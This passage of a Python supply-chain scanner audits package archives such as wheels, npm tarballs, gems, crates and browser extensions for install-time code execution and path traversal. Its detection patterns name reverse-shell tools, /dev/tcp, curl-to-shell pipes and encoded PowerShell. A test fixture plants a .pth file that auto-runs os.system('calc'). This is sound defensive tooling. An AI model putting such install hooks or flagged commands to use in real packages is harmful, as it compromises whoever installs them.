"""package_ecosystem_deep_scanner.py -- Bounded package-ecosystem supply-chain scanner.

Auto-detects and audits ZIP and TAR based package ecosystems with strict
zip-bomb, tar-bomb, and path-traversal guards:
  * `.whl`, `.nupkg`, `.vsix`, `.crx` (CRX2/CRX3 binary headers), `.jar`
  * npm tarballs (`.tgz` / `package/package.json` lifecycle scripts)
  * Python sdists (`.tar.gz` / `.zip` with `setup.py` + `PKG-INFO`)
  * RubyGems (`.gem` wrapping `data.tar.gz` and `extconf.rb` / `.rb` hooks)
  * Rust crates (`.crate` with `build.rs`)
  * Go module zips (`go.mod`, `//go:generate`, `func init()`)
  * Composer packages (`composer.json` scripts)

Bounds:
  * `max_disk_ratio = 0.15` (bounded against available disk space + 64 MiB cap)
  * `max_member_bytes = 4 * 1024 * 1024`
  * `max_members = 1024`
  * gzip streams are inflated with a hard cap and truncation/corruption fails
    closed with `pkg.archive.truncated_or_corrupt`.

Deterministic zero-weight findings grounded via `verdict.decide()`:
  * `pkg.whl.pth_code_exec`
  * `pkg.whl.suspicious_init_exec`
  * `pkg.pysdist.setup_exec`
  * `pkg.ext.dangerous_permissions`
  * `pkg.ext.obfuscated_js`
  * `pkg.nupkg.install_script_exec`
  * `pkg.vsix.install_script_exec`
  * `pkg.crx.install_script_exec`
  * `pkg.npm.install_script_exec`
  * `pkg.composer.install_script_exec`
  * `pkg.gem.install_script_exec`
  * `pkg.crate.build_rs_exec`
  * `pkg.gomod.generate_exec`
  * `pkg.gomod.init_exec`
  * `pkg.jar.native_jni_drop`
  * `pkg.archive.path_traversal`
  * `pkg.archive.truncated_or_corrupt`

Pure Python standard library + repo `models`/`verdict` only. Zero hardcoded
TOOL_P90 floats, zero hand-tuned weights, zero PII (basename-only evidence).

    python package_ecosystem_deep_scanner.py <package> [--compact] [--self-check]
"""
from __future__ import annotations

import argparse
import gzip
import io
import json
import os
import re
import shutil
import struct
import sys
import tarfile
import tempfile
import time
import zipfile
import zlib
from pathlib import Path
from typing import Any

from models import Finding, FindingsDoc
from verdict import decide

__all__ = [
    "SCHEMA_VERSION",
    "extract_zip_payload",
    "main",
    "scan_package",
]

SCHEMA_VERSION = "rewb.package_ecosystem.v1"
_MAX_TOTAL_DECOMP_CAP = 64 * 1024 * 1024
_MAX_NAMES_SNIFF = 2048

_PTH_EXEC_RE = re.compile(
    r"(?:^|[;\s])(?:import\s+|exec\s*\(|eval\s*\(|__import__\s*\(|subprocess\.|os\.system\s*\()",
    re.IGNORECASE,
)
_PY_SUSP_EXEC_RE = re.compile(
    r"(?:subprocess\.(?:Popen|run|call|check_output)|os\.system|os\.popen|exec\s*\(|eval\s*\()",
)
_PY_NET_ENC_RE = re.compile(
    r"(?:urllib\.request|requests\.(?:get|post)|http\.client|socket\.connect|base64\.b64decode)",
)
_JS_OBF_RE = re.compile(
    r"(?:\beval\s*\(|new\s+Function\s*\(|\batob\s*\(|String\.fromCharCode|child_process)",
)
_PS1_EXEC_RE = re.compile(
    r"(?:Invoke-Expression|\bIEX\b|-EncodedCommand|-enc\s+|DownloadString|Start-Process|cmd\.exe\s+/c)",
    re.IGNORECASE,
)
_SHELL_EXEC_RE = re.compile(
    r"(?:\bcurl\b|\bwget\b|Invoke-(?:WebRequest|Expression)|\bIEX\b|DownloadString|"
    r"\bpowershell(?:\.exe)?\b|\bpwsh\b|\bcmd(?:\.exe)?\s+/c\b|"
    r"\b(?:bash|sh)\b\s+-c\b|\|\s*(?:sh|bash)\b|"
    r"\b(?:node|python[0-9.]*|perl|ruby|php)\s+-[cer]\b|"
    r"\beval\s*\(|\bchild_process\b|\bexecSync\s*\(|\bspawnSync\s*\(|"
    r"\bbase64\s+(?:-d|--decode)\b|\bnc\s+-[el]|\bncat\b|/dev/tcp/|"
    r"\b(?:os\.system|subprocess\.(?:run|Popen|call|check_output))\b|"
    r"\bchmod\s+\+x\b|\brm\s+-rf\b)",
    re.IGNORECASE,
)
_RB_EXEC_RE = re.compile(
    r"(?:\bsystem\s*\(|\bexec\s*\(|Kernel\.(?:system|exec)|\bOpen3\.|\bIO\.popen\b|"
    r"`[^`\n]+`|%x[\(\{\[]|\bProcess\.spawn\b|\bspawn\s*\()",
)
_RB_NET_RE = re.compile(
    r"(?:Net::HTTP|open-uri|URI\.open|\bTCPSocket\b|\bUDPSocket\b|Socket\.new|"
    r"\b(?:curl|wget)\b|base64|https?://)",
)
_BUILD_RS_EXEC_RE = re.compile(r"(?:std::process::Command|process::Command|\bCommand::new\s*\()")
_BUILD_RS_NET_RE = re.compile(
    r"(?:https?://|TcpStream::connect|\breqwest\b|\bureq\b|\bcurl\b|\bwget\b|\bbase64\b|"
    r"\b(?:sh|bash|cmd|powershell|pwsh)\b)",
    re.IGNORECASE,
)
_BUILD_RS_SHELL_RE = re.compile(
    r"Command::new\s*\(\s*\"(?:sh|bash|cmd|powershell|pwsh|curl|wget|python[0-9.]*|node|perl|ruby|php)\"",
    re.IGNORECASE,
)
_GO_GENERATE_LINE_RE = re.compile(r"^\s*//go:generate\b", re.MULTILINE)
_GO_INIT_DECL_RE = re.compile(r"\bfunc\s+init\s*\(\s*\)")
_GO_INIT_EXEC_RE = re.compile(r"\"os/exec\"|\bsyscall\.Exec\b|\bos\.StartProcess\b")
_CRX_ON_INSTALLED_RE = re.compile(r"\bonInstalled\b")
_CRX_INSTALL_DYN_RE = re.compile(
    r"(?:\beval\s*\(|new\s+Function\s*\(|\batob\s*\(|\bimportScripts\s*\(|\bchild_process\b)",
)
_INSTALL_SCRIPT_PREFIXES: tuple[str, ...] = (
    "install",
    "setup",
    "postinstall",
    "preinstall",
    "bootstrap",
    "init",
)

_CRX_DANGEROUS_PERMS: frozenset[str] = frozenset(
    {
        "<all_urls>",
        "*://*/*",
        "http://*/*",
        "https://*/*",
        "debugger",
        "nativeMessaging",
        "webRequestBlocking",
        "proxy",
    }
)
_NATIVE_EXTS: tuple[str, ...] = (".dll", ".so", ".dylib", ".exe")
_WANT_SUFFIXES: tuple[str, ...] = (
    ".pth",
    ".py",
    ".rb",
    ".rs",
    ".go",
    ".ps1",
    ".sh",
    ".bat",
    ".cmd",
    ".js",
    ".mjs",
    ".cjs",
    ".gemspec",
    ".mf",
)
_WANT_BASES: frozenset[str] = frozenset(
    {
        "manifest.json",
        "package.json",
        "composer.json",
        "go.mod",
        "cargo.toml",
        "pkg-info",
        "setup.py",
        "data.tar.gz",
        "metadata.gz",
    }
)


def _basename(name: str) -> str:
    return name.replace("\\", "/").rsplit("/", 1)[-1][:128] or "member"


def _safe_member_name(name: str) -> bool:
    if not name or "\x00" in name:
        return False
    norm = name.replace("\\", "/")
    if norm.startswith("/") or re.match(r"^[a-zA-Z]:", norm):
        return False
    parts = [p for p in norm.split("/") if p]
    return ".." not in parts


def _safe_link_target(name: str, linkname: str) -> bool:
    if not _safe_member_name(name):
        return False
    if not linkname:
        return True
    return _safe_member_name(linkname)


def _wants_member(low: str, base: str) -> bool:
    return low.endswith(_WANT_SUFFIXES) or base in _WANT_BASES


def extract_zip_payload(raw: bytes) -> tuple[bytes, str | None]:
    """Strip CRX2/CRX3 binary header if present and return `(zip_bytes, crx_version)`."""
    if len(raw) >= 12 and raw[:4] == b"Cr24":
        version = struct.unpack("<I", raw[4:8])[0]
        if version == 2 and len(raw) >= 16:
            pubkey_len, sig_len = struct.unpack("<II", raw[8:16])
            offset = 16 + pubkey_len + sig_len
            if offset < len(raw) and raw[offset : offset + 4] == b"PK\x03\x04":
                return raw[offset:], "crx2"
        elif version == 3:
            hdr_len = struct.unpack("<I", raw[8:12])[0]
            offset = 12 + hdr_len
            if offset < len(raw) and raw[offset : offset + 4] == b"PK\x03\x04":
                return raw[offset:], "crx3"
        # Fallback: locate embedded PK\x03\x04 header within first 64 KiB
        idx = raw.find(b"PK\x03\x04", 4, min(len(raw), 65536))
        if idx != -1:
            return raw[idx:], f"crx{version}"
        raise ValueError("CRX header present but no embedded ZIP payload found")
    return raw, None


def _detect_ecosystem(name_low: str, names: list[str], crx_ver: str | None) -> str:
    if crx_ver is not None or name_low.endswith(".crx"):
        return "crx"
    if name_low.endswith(".whl"):
        return "whl"
    if name_low.endswith(".nupkg"):
        return "nupkg"
    if name_low.endswith(".vsix"):
        return "vsix"
    if name_low.endswith(".jar"):
        return "jar"
    if name_low.endswith(".gem"):
        return "gem"
    if name_low.endswith(".crate"):
        return "crate"

    low_names = [n.replace("\\", "/").lower() for n in names]
    bases = {n.rsplit("/", 1)[-1] for n in low_names}
    if any(".dist-info/" in n for n in low_names):
        return "whl"
    if "pkg-info" in bases or "setup.py" in bases:
        return "pysdist"
    if any(n.endswith(".nuspec") for n in low_names):
        return "nupkg"
    if any(n.endswith("extension.vsixmanifest") or n == "extension/package.json" for n in low_names):
        return "vsix"
    if "composer.json" in bases:
        return "composer"
    if "go.mod" in bases:
        return "gomod"
    if "metadata.gz" in bases and "data.tar.gz" in bases:
        return "gem"
    if "cargo.toml" in bases or any(n.endswith("build.rs") for n in low_names):
        return "crate"
    if "package/package.json" in low_names:
        return "npm"
    if "meta-inf/manifest.mf" in low_names:
        return "jar"
    if "manifest.json" in low_names:
        return "crx"
    if "package.json" in bases or name_low.endswith(".tgz"):
        return "npm"
    return "zip_pkg"


def _effective_total_cap(target: Path, max_disk_ratio: float) -> int:
    try:
        free = shutil.disk_usage(target.parent).free
        ratio_cap = int(free * max(0.0, min(1.0, max_disk_ratio)))
        return min(_MAX_TOTAL_DECOMP_CAP, max(1024 * 1024, ratio_cap))
    except OSError:
        return _MAX_TOTAL_DECOMP_CAP


def _read_member_bounded(zf: zipfile.ZipFile, info: zipfile.ZipInfo, limit: int) -> bytes:
    with zf.open(info, "r") as fh:
        return fh.read(limit + 1)[:limit]


def _gunzip_bounded(raw: bytes, limit: int) -> tuple[bytes, bool]:
    """Inflate a gzip stream with a hard output cap. Returns `(bytes, truncated)`."""
    with gzip.GzipFile(fileobj=io.BytesIO(raw), mode="rb") as gz:
        out = gz.read(limit + 1)
    if len(out) > limit:
        return out[:limit], True
    return out, False


def _script_commands(mdata: dict[str, Any]) -> list[tuple[str, str]]:
    scripts = mdata.get("scripts")
    if not isinstance(scripts, dict):
        return []
    out: list[tuple[str, str]] = []
    for key, value in scripts.items():
        if isinstance(value, str):
            out.append((str(key), value))
        elif isinstance(value, list):
            for item in value:
                if isinstance(item, str):
                    out.append((str(key), item))
        if len(out) >= 256:
            break
    return out


def _is_install_script_name(low: str, base: str) -> bool:
    if base.startswith(_INSTALL_SCRIPT_PREFIXES):
        return True
    return "/install" in low or "/scripts/" in low or "hook" in base


class _ScanState:
    def __init__(
        self,
        ecosystem: str,
        *,
        max_member_bytes: int,
        max_members: int,
        total_cap: int,
    ) -> None:
        self.ecosystem = ecosystem
        self.max_member_bytes = max_member_bytes
        self.max_members = max_members
        self.total_cap = total_cap
        self.members_scanned = 0
        self.total_read = 0
        self.hits: dict[str, list[str]] = {
            "traversal": [],
            "pth": [],
            "init_exec": [],
            "dangerous_perms": [],
            "obf_js": [],
            "ps1": [],
            "native_drops": [],
            "encrypted": [],
            "npm_scripts": [],
            "pysdist_setup": [],
            "gem_scripts": [],
            "crate_build_rs": [],
            "gomod_generate": [],
            "gomod_init": [],
            "composer_scripts": [],
            "vsix_scripts": [],
            "crx_scripts": [],
        }
        self.hooks: dict[str, set[str]] = {}
        self.live_ref_findings: list[Finding] = []
        self.live_ref_files = 0
        self.has_main_class = False
        self.vsix_startup = False
        self.vsix_child_proc = False
        self.truncated = False
        self.archive_error = False
        self.member_limit_hit = False

    def add_hook(self, kind: str, hook: str) -> None:
        self.hooks.setdefault(kind, set()).add(hook)


def _add_live_ref_findings(state: _ScanState, text: str, base: str) -> None:
    if state.live_ref_files >= 64:
        return
    state.live_ref_files += 1
    import fixpoint_decomposer as _fxp  # noqa: PLC0415
    import primitive_live_resolver as _plr  # noqa: PLC0415

    for ref_uri in _fxp._extract_supply_chain_refs(text, artifact_name=base):
        if len(state.live_ref_findings) >= 8:
            break
        ref_rep = _plr.resolve_live_ref(ref_uri, live_network=False)
        for rf in ref_rep.get("findings") or ():
            if isinstance(rf, dict) and rf.get("rule") and len(state.live_ref_findings) < 8:
                ev = dict(rf.get("evidence") or {})
                ev.setdefault("member", base)
                state.live_ref_findings.append(
                    Finding(
                        rule=str(rf["rule"]),
                        severity=str(rf.get("severity") or "high"),
                        message=str(rf.get("message") or f"Malicious supply-chain ref {ref_uri}"),
                        evidence=ev,
                    )
                )


def _inspect_script_json(state: _ScanState, base: str, text: str, hit_key: str, hook_kind: str) -> None:
    try:
        mdata = json.loads(text)
    except (json.JSONDecodeError, ValueError):
        return
    if not isinstance(mdata, dict):
        return
    for hook, cmd in _script_commands(mdata):
        if _SHELL_EXEC_RE.search(cmd):
            state.hits[hit_key].append(base)
            state.add_hook(hook_kind, hook)


def _build_rs_suspicious(text: str) -> bool:
    if _BUILD_RS_SHELL_RE.search(text):
        return True
    return bool(_BUILD_RS_EXEC_RE.search(text) and _BUILD_RS_NET_RE.search(text))


def _process_extension_member(state: _ScanState, low: str, base: str, text: str) -> None:
    eco = state.ecosystem
    if base == "manifest.json":
        try:
            mdata = json.loads(text)
        except (json.JSONDecodeError, ValueError):
            mdata = {}
        if isinstance(mdata, dict):
            perms = list(mdata.get("permissions") or []) + list(mdata.get("host_permissions") or [])
            for perm in perms:
                if isinstance(perm, str) and perm in _CRX_DANGEROUS_PERMS:
                    state.hits["dangerous_perms"].append(perm)
    elif base == "package.json":
        try:
            pdata = json.loads(text)
        except (json.JSONDecodeError, ValueError):
            pdata = {}
        if isinstance(pdata, dict) and eco == "vsix":
            acts = pdata.get("activationEvents") or []
            if any(a in ("*", "onStartupFinished") for a in acts if isinstance(a, str)):
                state.vsix_startup = True
            for hook, cmd in _script_commands(pdata):
                if _SHELL_EXEC_RE.search(cmd):
                    state.hits["vsix_scripts"].append(base)
                    state.add_hook("vsix", hook)
    elif low.endswith((".js", ".mjs", ".cjs")):
        if _JS_OBF_RE.search(text):
            state.hits["obf_js"].append(base)
            if "child_process" in text and eco == "vsix":
                state.vsix_child_proc = True
        if eco == "crx" and _CRX_ON_INSTALLED_RE.search(text) and _CRX_INSTALL_DYN_RE.search(text):
            state.hits["crx_scripts"].append(base)
    elif low.endswith((".ps1", ".sh", ".bat", ".cmd")) and _is_install_script_name(low, base):
        suspicious = bool(_PS1_EXEC_RE.search(text)) if low.endswith(".ps1") else bool(_SHELL_EXEC_RE.search(text))
        if suspicious:
            key = "vsix_scripts" if eco == "vsix" else "crx_scripts"
            state.hits[key].append(base)


def _process_member(state: _ScanState, low: str, base: str, text: str, data: bytes) -> None:
    eco = state.ecosystem
    if eco == "whl":
        if low.endswith(".pth") and _PTH_EXEC_RE.search(text):
            state.hits["pth"].append(base)
        elif base in ("__init__.py", "setup.py") and _PY_SUSP_EXEC_RE.search(text) and _PY_NET_ENC_RE.search(text):
            state.hits["init_exec"].append(base)
        if low.endswith(".py"):
            _add_live_ref_findings(state, text, base)
    elif eco == "pysdist":
        if low.endswith(".pth") and _PTH_EXEC_RE.search(text):
            state.hits["pth"].append(base)
        if base == "setup.py" and _PY_SUSP_EXEC_RE.search(text) and _PY_NET_ENC_RE.search(text):
            state.hits["pysdist_setup"].append(base)
        if low.endswith(".py"):
            _add_live_ref_findings(state, text, base)
    elif eco == "npm":
        if base == "package.json":
            _inspect_script_json(state, base, text, "npm_scripts", "npm")
    elif eco == "composer":
        if base == "composer.json":
            _inspect_script_json(state, base, text, "composer_scripts", "composer")
    elif eco == "gem":
        if base == "data.tar.gz":
            _scan_gem_data(state, data)
        elif low.endswith((".rb", ".gemspec")) and _RB_EXEC_RE.search(text) and _RB_NET_RE.search(text):
            state.hits["gem_scripts"].append(base)
    elif eco == "crate":
        if base == "build.rs" and _build_rs_suspicious(text):
            state.hits["crate_build_rs"].append(base)
    elif eco == "gomod":
        if low.endswith(".go"):
            if _GO_GENERATE_LINE_RE.search(text):
                for line in text.splitlines():
                    if _GO_GENERATE_LINE_RE.match(line) and _SHELL_EXEC_RE.search(line):
                        state.hits["gomod_generate"].append(base)
                        break
            if _GO_INIT_DECL_RE.search(text) and _GO_INIT_EXEC_RE.search(text):
                state.hits["gomod_init"].append(base)
    elif eco in ("crx", "vsix"):
        _process_extension_member(state, low, base, text)
    elif eco == "nupkg":
        ps1_hit = low.endswith(".ps1") and bool(_PS1_EXEC_RE.search(text))
        shell_hit = low.endswith((".sh", ".cmd", ".bat")) and bool(_SHELL_EXEC_RE.search(text))
        if ps1_hit or shell_hit:
            state.hits["ps1"].append(base)
    elif eco == "jar" and low == "meta-inf/manifest.mf" and "main-class:" in text.lower():
        state.has_main_class = True


def _scan_gem_data(state: _ScanState, data: bytes) -> None:
    remaining = state.total_cap - state.total_read
    if remaining <= 0:
        state.truncated = True
        return
    try:
        inner, trunc = _gunzip_bounded(data, min(remaining, _MAX_TOTAL_DECOMP_CAP))
    except (OSError, EOFError, ValueError, zlib.error):
        state.archive_error = True
        return
    if trunc:
        state.truncated = True
    if inner:
        _scan_tar(state, inner)


def _scan_zip(state: _ScanState, zip_payload: bytes, max_members: int) -> None:
    try:
        zf = zipfile.ZipFile(io.BytesIO(zip_payload), "r")
    except (zipfile.BadZipFile, OSError, ValueError, EOFError):
        state.archive_error = True
        return
    with zf:
        try:
            infos = zf.infolist()
        except (zipfile.BadZipFile, OSError, ValueError, EOFError):
            state.archive_error = True
            return
        for idx, info in enumerate(infos):
            if idx >= max_members or state.members_scanned >= max_members:
                state.member_limit_hit = True
                break
            name = info.filename
            if not _safe_member_name(name):
                state.hits["traversal"].append(_basename(name))
                continue
            if info.is_dir():
                continue
            state.members_scanned += 1
            low = name.replace("\\", "/").lower()
            base = _basename(low)

            if (info.flag_bits & 0x1) != 0 or info.compress_type == 99:
                state.hits["encrypted"].append(base)
                continue

            if low.endswith(_NATIVE_EXTS):
                state.hits["native_drops"].append(base)
                continue

            if not _wants_member(low, base):
                continue
            if info.file_size > state.max_member_bytes or state.total_read >= state.total_cap:
                continue

            remaining = min(state.max_member_bytes, state.total_cap - state.total_read)
            if remaining <= 0:
                continue
            try:
                data = _read_member_bounded(zf, info, remaining)
            except (zipfile.BadZipFile, OSError, EOFError, RuntimeError, ValueError, zlib.error):
                state.archive_error = True
                continue
            state.total_read += len(data)
            text = data.decode("utf-8", "replace")
            _process_member(state, low, base, text, data)


def _scan_tar_stream(state: _ScanState, tf: tarfile.TarFile) -> None:
    for idx, member in enumerate(tf):
        if idx >= state.max_members or state.members_scanned >= state.max_members:
            state.member_limit_hit = True
            break
        name = member.name
        low = name.replace("\\", "/").lower()
        base = _basename(low)
        if member.issym() or member.islnk():
            if not _safe_link_target(name, member.linkname or ""):
                state.hits["traversal"].append(base)
            continue
        if not member.isreg():
            continue
        if not _safe_member_name(name):
            state.hits["traversal"].append(base)
            continue
        state.members_scanned += 1
        if low.endswith(_NATIVE_EXTS):
            state.hits["native_drops"].append(base)
            continue
        if not _wants_member(low, base):
            continue
        if member.size > state.max_member_bytes or state.total_read >= state.total_cap:
            continue
        remaining = min(state.max_member_bytes, state.total_cap - state.total_read)
        if remaining <= 0:
            continue
        try:
            fh = tf.extractfile(member)
            if fh is None:
                continue
            data = fh.read(remaining)
        except (tarfile.TarError, OSError, EOFError, zlib.error):
            state.archive_error = True
            continue
        state.total_read += len(data)
        text = data.decode("utf-8", "replace")
        _process_member(state, low, base, text, data)


def _scan_tar(state: _ScanState, tar_bytes: bytes) -> None:
    try:
        with tarfile.open(fileobj=io.BytesIO(tar_bytes), mode="r:") as tf:
            _scan_tar_stream(state, tf)
    except (tarfile.TarError, OSError, EOFError, ValueError, zlib.error):
        state.archive_error = True


def _tar_member_names(tar_bytes: bytes) -> list[str]:
    names: list[str] = []
    if not tar_bytes:
        return names
    try:
        with tarfile.open(fileobj=io.BytesIO(tar_bytes), mode="r:") as tf:
            for idx, member in enumerate(tf):
                if idx >= _MAX_NAMES_SNIFF:
                    break
                names.append(member.name)
    except (tarfile.TarError, OSError, ValueError, EOFError):
        pass
    return names


def _zip_member_names(zip_payload: bytes) -> list[str]:
    try:
        with zipfile.ZipFile(io.BytesIO(zip_payload), "r") as zf:
            return zf.namelist()[:_MAX_NAMES_SNIFF]
    except (zipfile.BadZipFile, OSError, ValueError, EOFError):
        return []


def _container_payload(name_low: str, raw: bytes, crx_ver: str | None) -> tuple[str, bytes]:
    if crx_ver is not None:
        return "zip", raw
    if raw[:4] in (b"PK\x03\x04", b"PK\x05\x06"):
        return "zip", raw
    if raw[:2] == b"\x1f\x8b":
        return "gzip_tar", raw
    if name_low.endswith((".tgz", ".tar.gz", ".crate")):
        return "gzip_tar", raw
    if name_low.endswith((".gem", ".tar")):
        return "tar", raw
    if len(raw) > 265 and raw[257:262] == b"ustar":
        return "tar", raw
    if name_low.endswith((".zip", ".whl", ".nupkg", ".vsix", ".crx", ".jar")):
        return "zip", raw
    return "unknown", raw


def _build_findings(state: _ScanState) -> list[Finding]:
    eco = state.ecosystem
    hits = state.hits
    findings: list[Finding] = []

    def add_rule(rule: str, severity: str, message: str, evidence: dict[str, Any]) -> None:
        findings.append(Finding(rule=rule, severity=severity, message=message, evidence=evidence))

    if hits["traversal"]:
        add_rule(
            "pkg.archive.path_traversal",
            "high",
            "Archive contains path-traversal or absolute member entries",
            {"members": sorted(set(hits["traversal"]))[:10], "ecosystem": eco},
        )
    if hits["pth"]:
        add_rule(
            "pkg.whl.pth_code_exec",
            "high",
            "Python wheel .pth file executes code automatically at interpreter startup",
            {"files": sorted(set(hits["pth"]))[:10], "ecosystem": eco},
        )
    if hits["init_exec"]:
        add_rule(
            "pkg.whl.suspicious_init_exec",
            "medium",
            "Python wheel __init__/setup combines OS execution with network/encoded payloads",
            {"files": sorted(set(hits["init_exec"]))[:10], "ecosystem": eco},
        )
    if hits["pysdist_setup"]:
        add_rule(
            "pkg.pysdist.setup_exec",
            "high",
            "Python sdist setup.py combines OS execution with network or encoded payloads",
            {"files": sorted(set(hits["pysdist_setup"]))[:10], "ecosystem": eco},
        )
    perms = list(hits["dangerous_perms"])
    if state.vsix_startup and state.vsix_child_proc:
        perms.append("onStartupFinished+child_process")
    if perms:
        add_rule(
            "pkg.ext.dangerous_permissions",
            "high",
            "Extension requests dangerous host/debugger/native permissions",
            {"permissions": sorted(set(perms))[:10], "ecosystem": eco},
        )
    if hits["obf_js"]:
        add_rule(
            "pkg.ext.obfuscated_js",
            "medium",
            "Extension JavaScript uses dynamic eval/Function/atob or child_process",
            {"files": sorted(set(hits["obf_js"]))[:10], "ecosystem": eco},
        )
    if hits["ps1"]:
        add_rule(
            "pkg.nupkg.install_script_exec",
            "high",
            "NuGet PowerShell install script executes encoded or dynamic commands",
            {"files": sorted(set(hits["ps1"]))[:10], "ecosystem": eco},
        )
    if hits["npm_scripts"]:
        add_rule(
            "pkg.npm.install_script_exec",
            "high",
            "npm package lifecycle script invokes shell, network, or encoded execution",
            {
                "files": sorted(set(hits["npm_scripts"]))[:10],
                "hooks": sorted(state.hooks.get("npm", set()))[:10],
                "ecosystem": eco,
            },
        )
    if hits["composer_scripts"]:
        add_rule(
            "pkg.composer.install_script_exec",
            "high",
            "Composer lifecycle script invokes shell, network, or encoded execution",
            {
                "files": sorted(set(hits["composer_scripts"]))[:10],
                "hooks": sorted(state.hooks.get("composer", set()))[:10],
                "ecosystem": eco,
            },
        )
    if hits["gem_scripts"]:
        add_rule(
            "pkg.gem.install_script_exec",
            "high",
            "Ruby gem install or native-extension script combines process execution with network or encoded payloads",
            {"files": sorted(set(hits["gem_scripts"]))[:10], "ecosystem": eco},
        )
    if hits["crate_build_rs"]:
        add_rule(
            "pkg.crate.build_rs_exec",
            "high",
            "Crate build.rs executes shell/process commands or combines process execution with network access",
            {"files": sorted(set(hits["crate_build_rs"]))[:10], "ecosystem": eco},
        )
    if hits["gomod_generate"]:
        add_rule(
            "pkg.gomod.generate_exec",
            "high",
            "Go module //go:generate directive invokes shell, network, or encoded execution",
            {"files": sorted(set(hits["gomod_generate"]))[:10], "ecosystem": eco},
        )
    if hits["gomod_init"]:
        add_rule(
            "pkg.gomod.init_exec",
            "high",
            "Go module init() function executes external processes",
            {"files": sorted(set(hits["gomod_init"]))[:10], "ecosystem": eco},
        )
    if hits["vsix_scripts"]:
        add_rule(
            "pkg.vsix.install_script_exec",
            "high",
            "VSIX extension install or lifecycle script invokes shell, network, or encoded execution",
            {
                "files": sorted(set(hits["vsix_scripts"]))[:10],
                "hooks": sorted(state.hooks.get("vsix", set()))[:10],
                "ecosystem": eco,
            },
        )
    if hits["crx_scripts"]:
        add_rule(
            "pkg.crx.install_script_exec",
            "high",
            "Extension onInstalled handler or install script uses dynamic code execution",
            {"files": sorted(set(hits["crx_scripts"]))[:10], "ecosystem": eco},
        )
    if hits["native_drops"] and eco in ("jar", "nupkg"):
        add_rule(
            "pkg.jar.native_jni_drop",
            "high" if (eco == "jar" and state.has_main_class) else "medium",
            "Package bundles native executable/library payloads",
            {
                "binaries": sorted(set(hits["native_drops"]))[:10],
                "has_main_class": state.has_main_class,
                "ecosystem": eco,
            },
        )
    if hits["encrypted"]:
        add_rule(
            "container.archive.encrypted_opaque_payload",
            "medium",
            "Package archive contains password-encrypted member(s) opaque to static inspection",
            {"members": sorted(set(hits["encrypted"]))[:10], "encrypted": True, "ecosystem": eco},
        )
    if state.truncated or state.archive_error:
        add_rule(
            "pkg.archive.truncated_or_corrupt",
            "high",
            "Package archive stream exceeded bounded decompression cap or could not be fully parsed",
            {
                "truncated": state.truncated,
                "archive_error": state.archive_error,
                "ecosystem": eco,
            },
        )
    if state.live_ref_findings:
        findings.extend(state.live_ref_findings)
    findings.sort(key=lambda f: (f.rule, f.message))
    return findings


def scan_package(
    path: str | Path,
    *,
    max_disk_ratio: float = 0.15,
    max_member_bytes: int = 4 * 1024 * 1024,
    max_members: int = 1024,
) -> dict[str, Any]:
    """Scan a supported package archive with bounded ZIP/TAR decompression."""
    started = time.perf_counter()
    target = Path(path)
    if not target.is_file():
        raise FileNotFoundError(f"package not found: {target.name}")
    file_size = target.stat().st_size
    if file_size > _MAX_TOTAL_DECOMP_CAP:
        raise ValueError(f"package exceeds 64 MiB cap ({file_size} bytes)")

    raw_bytes = target.read_bytes()
    zip_payload, crx_ver = extract_zip_payload(raw_bytes)
    total_cap = _effective_total_cap(target, max_disk_ratio)
    name_low = target.name.lower()
    container, payload = _container_payload(name_low, raw_bytes if crx_ver is None else zip_payload, crx_ver)

    tar_bytes: bytes | None = None
    zip_bytes: bytes | None = None
    gzip_truncated = False
    gzip_failed = False

    if container == "zip":
        zip_bytes = payload
        ecosystem = _detect_ecosystem(name_low, _zip_member_names(zip_bytes), crx_ver)
    elif container == "gzip_tar":
        try:
            tar_bytes, gzip_truncated = _gunzip_bounded(payload, min(total_cap, _MAX_TOTAL_DECOMP_CAP))
        except (OSError, EOFError, ValueError, zlib.error):
            tar_bytes = b""
            gzip_failed = True
        ecosystem = _detect_ecosystem(name_low, _tar_member_names(tar_bytes or b""), crx_ver)
    elif container == "tar":
        tar_bytes = payload
        ecosystem = _detect_ecosystem(name_low, _tar_member_names(tar_bytes), crx_ver)
    else:
        ecosystem = _detect_ecosystem(name_low, [], crx_ver)

    state = _ScanState(
        ecosystem,
        max_member_bytes=max_member_bytes,
        max_members=max_members,
        total_cap=total_cap,
    )
    if gzip_truncated:
        state.truncated = True
    if gzip_failed:
        state.archive_error = True

    if container == "zip" and zip_bytes is not None:
        _scan_zip(state, zip_bytes, max_members)
    elif container in ("tar", "gzip_tar") and tar_bytes:
        _scan_tar(state, tar_bytes)
    elif container != "zip":
        state.archive_error = True

    findings = _build_findings(state)
    doc = FindingsDoc(findings=findings, authority="format")
    vdoc = decide(doc, plan_status="ok", predicted_p90=0.0, budget_s=None)
    elapsed_ms = round((time.perf_counter() - started) * 1000.0, 3)

    return {
        "schema_version": SCHEMA_VERSION,
        "artifact": target.name,
        "ecosystem": ecosystem,
        "crx_header": crx_ver,
        "members_scanned": state.members_scanned,
        "findings": [
            {"rule": f.rule, "severity": f.severity, "message": f.message, "evidence": f.evidence}
            for f in findings
        ],
        "verdict": {
            "decision": vdoc.decision,
            "reasons": list(vdoc.reasons),
            "severity_counts": dict(vdoc.severity_counts),
        },
        "elapsed_ms": elapsed_ms,
    }


def _build_zip_bytes(entries: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for name, content in entries.items():
            zf.writestr(name, content)
    return buf.getvalue()


def _build_tar_bytes(entries: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tf:
        for name, content in entries.items():
            info = tarfile.TarInfo(name)
            info.size = len(content)
            info.mode = 0o644
            tf.addfile(info, io.BytesIO(content))
    return buf.getvalue()


def _build_tar_gz_bytes(entries: dict[str, bytes]) -> bytes:
    return gzip.compress(_build_tar_bytes(entries), mtime=0)


def _rules_of(report: dict[str, Any]) -> set[str]:
    return {str(f["rule"]) for f in report["findings"]}


def _assert_clean(report: dict[str, Any], label: str) -> None:
    if report["findings"] or report["verdict"]["decision"] != "allow":
        raise AssertionError(f"{label} FP: {report}")


def _run_fixtures(root: Path) -> dict[str, Any]:
    # 1. Malicious .whl with .pth auto-exec
    bad_whl = root / "evil-1.0-py3-none-any.whl"
    bad_whl.write_bytes(
        _build_zip_bytes(
            {
                "evil-1.0.dist-info/METADATA": b"Name: evil\nVersion: 1.0\n",
                "evil_hook.pth": b"import os; os.system('calc')\n",
            }
        )
    )
    r_bad_whl = scan_package(bad_whl)
    rules_bad_whl = _rules_of(r_bad_whl)
